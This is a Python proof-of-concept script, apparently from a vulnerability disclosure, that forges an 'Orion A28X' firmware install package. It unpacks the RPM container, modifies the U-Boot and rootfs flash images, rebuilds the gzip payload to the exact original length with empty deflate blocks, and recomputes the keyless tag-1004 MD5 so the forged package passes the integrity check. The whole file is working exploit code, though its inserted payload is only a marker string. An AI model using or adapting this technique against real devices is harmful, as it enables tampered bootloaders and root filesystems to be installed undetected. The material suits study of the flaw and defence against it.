#!/usr/bin/env python3
"""B10-26 PoC: forge an Orion A28X install package without any key.

usage: forge_pkg.py <stock_install.bin> <out_dir> [--marker TEXT]

The vendor package is a big-endian RPM container: lead(96) | signature header | main header |
gzip(cpio(8 files)).  The only integrity value that covers the payload is the *keyless* MD5 in
signature-header tag 1004 (MD5 over main header + payload).  This script
  1. unpacks payload -> cpio and changes files inside it: a marker over the first plain-text "U-Boot " banner
     string of u-boot-nbs5700e.bin, the same marker at offset 0x180000 of rootfs.ubi (both are flash targets),
     and 0x400 NUL bytes in the text file System.map (not a flash target; keeps the rebuilt member small enough),
  2. re-compresses the cpio and pads the raw deflate stream with empty blocks so the gzip member has
     EXACTLY the original length (nothing else in the container has to change),
  3. writes
       forged.bin          payload changed + tag-1004 MD5 recomputed  (what an attacker ships)
       forged_stalemd5.bin payload changed, tag-1004 MD5 left as is     (shows what the gate checks)
       badmagic.bin        original file with the lead magic damaged    (negative control)
"""
import hashlib
import struct
import sys
import zlib

UBOOT = 'u-boot-nbs5700e.bin'
ROOTFS = 'rootfs.ubi'


class BitWriter:
    def __init__(self):
        self.buf = bytearray()
        self.bit = 0

    def put(self, value, nbits):          # LSB-first, as deflate requires
        for i in range(nbits):
            if self.bit == 0:
                self.buf.append(0)
            if (value >> i) & 1:
                self.buf[-1] |= 1 << self.bit
            self.bit = (self.bit + 1) & 7

    def align(self):
        self.bit = 0

    def stored(self, final, data=b''):
        self.put(1 if final else 0, 1)
        self.put(0, 2)
        self.align()
        self.buf += struct.pack('<HH', len(data), 0xFFFF ^ len(data)) + data

    def fixed_empty(self, final):         # empty fixed-Huffman block: only the end-of-block code (7 zero bits)
        self.put(1 if final else 0, 1)
        self.put(1, 2)
        self.put(0, 7)


def deflate_padding(n):
    """n (>=2) bytes of valid deflate blocks that emit nothing and end with a BFINAL block.

    Building blocks (BitWriter gives the exact byte length): A = empty stored block (5 bytes when
    byte-aligned, 4 when it follows a 10-bit fixed block), X = empty non-final fixed-Huffman block
    (10 bits), XF/F = the same with BFINAL set.
    """
    for a in range(0, n // 5 + 2):
        for k in range(1, 10):                       # k fixed-Huffman blocks, the last one final
            for pre in (False, True):
                for stored_final in (False, True):
                    ops = ['X'] * (1 if pre else 0) + ['A'] * a + ['X'] * (k - 1)
                    fin = 'A!' if stored_final else 'X!'
                    if pre and stored_final and k != 1:
                        continue
                    w = BitWriter()
                    for op in ops:
                        if op == 'A':
                            w.stored(False)
                        else:
                            w.fixed_empty(False)
                    if fin == 'A!':
                        w.stored(True)
                    else:
                        w.fixed_empty(True)
                    if len(w.buf) == n:
                        return bytes(w.buf)
    raise SystemExit(f'no empty deflate block sequence of exactly {n} bytes')


def regzip_same_length(data, target_len):
    """gzip member (header copied semantics: no name, mtime 0, XFL 2, OS 3) with exactly target_len bytes."""
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    body = co.compress(data) + co.flush(zlib.Z_SYNC_FLUSH)      # ends with an empty stored block
    n = target_len - 10 - 8 - len(body)
    if n < 2:
        raise SystemExit(f'compressed body too long for an exact-length rebuild (padding {n})')
    raw = body + deflate_padding(n)
    back = zlib.decompressobj(-15)
    if back.decompress(raw) != data or not back.eof or back.unused_data:
        raise SystemExit('self-check failed: rebuilt deflate stream does not decode to the input')
    hdr = bytes.fromhex('1f8b0800000000000203')
    return hdr + raw + struct.pack('<II', zlib.crc32(data) & 0xffffffff, len(data) & 0xffffffff)


def cpio_entries(blob):
    out, off = [], 0
    while True:
        assert blob[off:off + 6] in (b'070701', b'070702'), blob[off:off + 6]
        f = lambda i: int(blob[off + 6 + 8 * i: off + 14 + 8 * i], 16)
        size, nsz = f(6), f(11)
        name = blob[off + 110: off + 110 + nsz - 1]
        doff = (off + 110 + nsz + 3) & ~3
        if name == b'TRAILER!!!':
            break
        out.append((name.decode(), doff, size))
        off = (doff + size + 3) & ~3
    return out


def main():
    src, out = sys.argv[1], sys.argv[2]
    marker = b'B10-26-PoC'
    d = bytearray(open(src, 'rb').read())
    assert d[:4] == bytes.fromhex('edabeedb')
    nidx, hsize = struct.unpack_from('>II', d, 96 + 8)
    sig_data = 96 + 16 + 16 * nidx
    main_off = (sig_data + hsize + 7) & ~7
    # locate tag 1004 (MD5) and tag 1000 (SIGSIZE) in the signature header
    md5_off = sigsize_off = None
    for i in range(nidx):
        tag, typ, o, cnt = struct.unpack_from('>iIII', d, 96 + 16 + 16 * i)
        if tag == 1004:
            assert (typ, cnt) == (7, 16)
            md5_off = sig_data + o
        if tag == 1000:
            sigsize_off = sig_data + o
    nidx2, hsize2 = struct.unpack_from('>II', d, main_off + 8)
    payload_off = main_off + 16 + 16 * nidx2 + hsize2
    payload = bytes(d[payload_off:])
    cpio = zlib.decompressobj(31).decompress(payload)
    ent = cpio_entries(cpio)
    cpio = bytearray(cpio)
    changes = []
    for name, doff, size in ent:
        name = name[2:] if name.startswith('./') else name
        if name == UBOOT:
            pos = cpio.index(b'U-Boot ', doff, doff + size)
            cpio[pos:pos + len(marker)] = marker
            changes.append(f'{name}@{pos - doff:#x}: "U-Boot " -> "{marker.decode()}" (banner string overwritten)')
        if name == ROOTFS:
            pos = doff + 0x180000
            cpio[pos:pos + len(marker)] = marker
            changes.append(f'{name}@{pos - doff:#x}: "{marker.decode()}" written over the image data')
        if name.startswith('System.map'):          # not a flash target: absorbs the recompression size difference
            pos = doff + 0x1000
            cpio[pos:pos + 0x400] = bytes(0x400)
            changes.append(f'{name}@{pos - doff:#x}: 0x400 NUL bytes (text erased; file is not written to flash)')
    assert len(changes) == 3, changes
    new_payload = regzip_same_length(bytes(cpio), len(payload))
    assert len(new_payload) == len(payload)
    forged = bytearray(d[:payload_off]) + new_payload
    stale = bytes(forged)                                     # header digests untouched
    new_md5 = hashlib.md5(forged[main_off:]).digest()
    forged[md5_off:md5_off + 16] = new_md5
    bad = bytearray(d)
    bad[0] ^= 0xFF                                             # break the RPM lead magic
    import os
    os.makedirs(out, exist_ok=True)
    for fn, blob in (('forged.bin', bytes(forged)), ('forged_stalemd5.bin', stale), ('badmagic.bin', bytes(bad))):
        open(os.path.join(out, fn), 'wb').write(blob)
        print(f'{fn:22s} {len(blob):8d} bytes  md5(main header+payload)={hashlib.md5(blob[main_off:]).hexdigest()}'
              f'  sha256={hashlib.sha256(blob).hexdigest()}')
    print(f'stock                 {len(d):8d} bytes  md5(main header+payload)={hashlib.md5(bytes(d[main_off:])).hexdigest()}'
          f'  sha256={hashlib.sha256(bytes(d)).hexdigest()}')
    print(f'tag 1004 MD5 in stock header @0x{md5_off:x} = {bytes(d[md5_off:md5_off + 16]).hex()}')
    print(f'tag 1004 MD5 in forged.bin header = {new_md5.hex()}   (recomputed, no key involved)')
    print(f'container: lead+headers 0..0x{payload_off:x} unchanged except tag 1004; payload @0x{payload_off:x} '
          f'{len(payload)} -> {len(new_payload)} bytes')
    for c in changes:
        print('changed:', c)
    diff = sum(1 for a, b in zip(bytes(d), bytes(forged)) if a != b)
    print(f'bytes differing stock vs forged.bin: {diff}')


if __name__ == '__main__':
    main()
